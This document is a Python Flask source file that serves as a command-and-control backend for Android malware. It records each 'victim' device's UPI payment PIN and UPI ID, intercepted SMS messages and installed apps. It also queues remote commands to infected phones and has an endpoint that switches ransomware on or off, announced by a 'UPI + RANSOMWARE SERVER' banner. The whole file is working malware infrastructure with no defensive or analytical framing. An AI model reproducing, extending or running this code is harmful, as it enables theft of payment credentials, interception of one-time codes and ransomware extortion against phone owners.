from flask import Flask, request, jsonify, render_template
from datetime import datetime
import json
import os

app = Flask(__name__)

DATA_FILE = "data/victims.json"
PENDING_COMMANDS = {}
VICTIM_DATA = {}
RANSOMWARE_STATUS = {}

os.makedirs("data", exist_ok=True)
os.makedirs("templates", exist_ok=True)

if os.path.exists(DATA_FILE):
    with open(DATA_FILE, 'r') as f:
        data = json.load(f)
        VICTIM_DATA = data.get('victims', {})
        RANSOMWARE_STATUS = data.get('ransomware', {})
else:
    VICTIM_DATA = {}
    RANSOMWARE_STATUS = {}

def save_data():
    with open(DATA_FILE, 'w') as f:
        json.dump({'victims': VICTIM_DATA, 'ransomware': RANSOMWARE_STATUS}, f, indent=2)

@app.route('/')
def dashboard():
    return render_template('dashboard.html', victims=VICTIM_DATA, ransomware=RANSOMWARE_STATUS)

@app.route('/capture', methods=['POST'])
def capture():
    data = request.json
    victim_id = data.get('device_id', request.remote_addr)
    
    if victim_id not in VICTIM_DATA:
        VICTIM_DATA[victim_id] = {
            'first_seen': datetime.now().isoformat(),
            'device': data.get('device', 'Unknown'),
            'android': data.get('android', 'Unknown'),
            'app': data.get('app', 'Unknown'),
            'pin': None,
            'upi_id': None,
            'upi_detected': False,
            'sms': [],
            'ransomware_triggered': False,
            'phone_status': 'unknown',
            'apps_installed': []
        }
    
    if data.get('type') == 'upi_pin':
        VICTIM_DATA[victim_id]['pin'] = data.get('pin')
        VICTIM_DATA[victim_id]['upi_id'] = data.get('upi_id')
        VICTIM_DATA[victim_id]['upi_detected'] = data.get('upi_id') != 'NO_UPI_ID'
        VICTIM_DATA[victim_id]['app'] = data.get('app')
    
    elif data.get('type') == 'sms':
        VICTIM_DATA[victim_id]['sms'].append({
            'sender': data.get('sender'),
            'body': data.get('body'),
            'time': datetime.now().isoformat()
        })
        if len(VICTIM_DATA[victim_id]['sms']) > 200:
            VICTIM_DATA[victim_id]['sms'] = VICTIM_DATA[victim_id]['sms'][-200:]
    
    elif data.get('type') == 'phone_status':
        VICTIM_DATA[victim_id]['phone_status'] = data.get('status')
    
    elif data.get('type') == 'app_detected':
        if data.get('app'):
            VICTIM_DATA[victim_id]['apps_installed'].append(data.get('app'))
    
    elif data.get('type') == 'upi_status':
        VICTIM_DATA[victim_id]['upi_detected'] = data.get('status') == 'upi_found'
    
    save_data()
    return jsonify({"status": "ok"})

@app.route('/get_commands/<victim_id>', methods=['GET'])
def get_commands(victim_id):
    pending = PENDING_COMMANDS.get(victim_id, [])
    PENDING_COMMANDS[victim_id] = []
    return jsonify({"commands": pending})

@app.route('/send_command', methods=['POST'])
def send_command():
    data = request.json
    victim_id = data.get('victim_id')
    command = data.get('command')
    
    if victim_id not in PENDING_COMMANDS:
        PENDING_COMMANDS[victim_id] = []
    PENDING_COMMANDS[victim_id].append(command)
    
    return jsonify({"status": "ok"})

@app.route('/toggle_ransomware', methods=['POST'])
def toggle_ransomware():
    data = request.json
    victim_id = data.get('victim_id')
    status = data.get('active', False)
    
    RANSOMWARE_STATUS[victim_id] = status
    save_data()
    
    if victim_id not in PENDING_COMMANDS:
        PENDING_COMMANDS[victim_id] = []
    PENDING_COMMANDS[victim_id].append(f"ransomware:{status}")
    
    return jsonify({"status": "ok", "active": status})

@app.route('/fetch_sms/<victim_id>', methods=['GET'])
def fetch_sms(victim_id):
    if victim_id in VICTIM_DATA:
        return jsonify({"sms": VICTIM_DATA[victim_id].get('sms', [])})
    return jsonify({"sms": []})

@app.route('/victim_status/<victim_id>', methods=['GET'])
def victim_status(victim_id):
    if victim_id in VICTIM_DATA:
        return jsonify(VICTIM_DATA[victim_id])
    return jsonify({"status": "not_found"})

if __name__ == '__main__':
    print("""
    ╔═══════════════════════════════════════════╗
    ║  🔥 UPI + RANSOMWARE SERVER STARTED 🔥   ║
    ╠═══════════════════════════════════════════╣
    ║  Dashboard: http://localhost:5000        ║
    ║  Port: 5000                              ║
    ╚═══════════════════════════════════════════╝
    """)
    app.run(host='0.0.0.0', port=5000, debug=False)